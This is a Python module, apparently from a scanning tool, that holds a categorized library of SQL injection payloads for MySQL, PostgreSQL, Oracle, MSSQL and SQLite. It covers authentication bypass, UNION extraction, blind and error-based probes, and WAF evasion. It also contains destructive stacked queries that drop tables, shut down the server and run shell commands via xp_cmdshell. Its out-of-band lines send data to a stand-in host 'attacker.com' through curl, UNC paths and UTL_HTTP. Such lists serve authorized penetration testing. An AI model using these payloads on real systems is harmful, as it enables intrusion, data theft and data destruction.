# payloads/sqli.py
"""
Advanced SQL Injection Payloads (Professional Grade)
- Covers: Authentication Bypass, Union, Error-Based, Boolean/Time Blind, Stacked, WAF Bypass, and OOB Exfiltration
- Includes vendor-specific payloads for MySQL, PostgreSQL, Oracle, MSSQL, SQLite
- Categorized for modular scanning and expansion
"""

sqli_payloads = {
    "auth_bypass": [
        "' OR '1'='1 -- ",
        "' OR 1=1 -- ",
        "' OR '1'='1' /*",
        "' OR 1=1#",
        "' OR 1=1/*",
        "') OR ('1'='1",
        "admin'--",
        "' OR '' = '",
    ],

    "union": [
        "' UNION SELECT NULL--",
        "' UNION SELECT NULL,NULL--",
        "' UNION SELECT NULL,NULL,NULL--",
        "' UNION SELECT username,password FROM users--",
        "' UNION ALL SELECT @@version, user()--",   # MySQL
        "' UNION ALL SELECT version(), current_database()--",  # PostgreSQL
        "' UNION ALL SELECT banner FROM v$version--",          # Oracle
        "' UNION ALL SELECT @@version, SYSTEM_USER--",         # MSSQL
        "' ORDER BY 1--",
        "' ORDER BY 2--",
        "' ORDER BY 3--",
    ],

    "error_based": [
        "' AND (SELECT 1/0)--",
        "' AND (SELECT COUNT(*) FROM invalid_table)--",
        "' AND updatexml(1,concat(0x7e,(SELECT user())),0)--",    # MySQL
        "' AND extractvalue(rand(),concat(0x3a,(SELECT database())))--",
        "' AND CAST('test' AS INT)=1--",                          # MSSQL
        "' AND 1=convert(int, 'test')--",                         # MSSQL
        "' AND to_number('text')=1--",                            # Oracle
        "' AND sqlite_version()=3--",                             # SQLite
    ],

    "boolean_blind": [
        "' AND 1=1--",
        "' AND 1=2--",
        "' AND 'a'='a'--",
        "' AND 'a'='b'--",
        "' AND ASCII(SUBSTRING(@@version,1,1))=77--",  # MySQL/Postgres
        "' AND SUBSTR(version(),1,1)='5'--",           # Postgres
        "' AND LENGTH(database())>5--",                # MySQL
        "' AND (SELECT CASE WHEN (1=1) THEN 1 ELSE 0 END)--",  # MSSQL
    ],

    "time_blind": [
        "' OR IF(1=1, SLEEP(5), 0)--",   # MySQL
        "' OR IF(1=2, SLEEP(5), 0)--",
        "'; WAITFOR DELAY '0:0:5'--",    # MSSQL
        "' AND pg_sleep(5)--",           # PostgreSQL
        "' AND dbms_pipe.receive_message('a',5)--",  # Oracle
        "' AND RAISE(ABORT, 'delay')--", # SQLite (aborts but can leak timing)
    ],

    "stacked": [
        "'; DROP TABLE users--",
        "'; SHUTDOWN; --",
        "'; SELECT 1--",
        "'; EXEC xp_cmdshell('whoami')--",   # MSSQL
        "'; INSERT INTO users(username,password) VALUES('attacker','pwned')--",
    ],

    "waf_bypass": [
        "') OR ('1'='1",
        "' OR 1=1--+",
        "admin'--",
        "'/*!11111UNION*/ SELECT NULL--",
        "' OR 'a' LIKE 'a",
        "' OR 2>1--",
        "OR/**/1=1--",
        "UNIunionON SELselectECT NULL--",   # keyword splitting
        "'+OR+1=1--",                       # URL encoded
        "' oR 1=1--",                       # mixed case
        "%27%20OR%201=1--",                 # encoded
    ],

    "oob_exfiltration": [
        "'; LOAD_FILE('\\\\attacker.com\\file')--",   # MySQL
        "'; COPY (SELECT version()) TO PROGRAM 'curl attacker.com'--",  # PostgreSQL
        "'; EXEC xp_dirtree '\\\\attacker.com\\share'--",               # MSSQL
        "' UNION SELECT UTL_HTTP.request('http://attacker.com/') FROM dual--", # Oracle
    ]
}

def get_sqli_payloads(category: str = None):
    """
    Retrieve SQLi payloads.
    :param category: (optional) category name (e.g., 'union', 'time_blind').
    :return: list of payloads
    """
    if category and category in sqli_payloads:
        return sqli_payloads[category]
    return [p for cat in sqli_payloads.values() for p in cat]
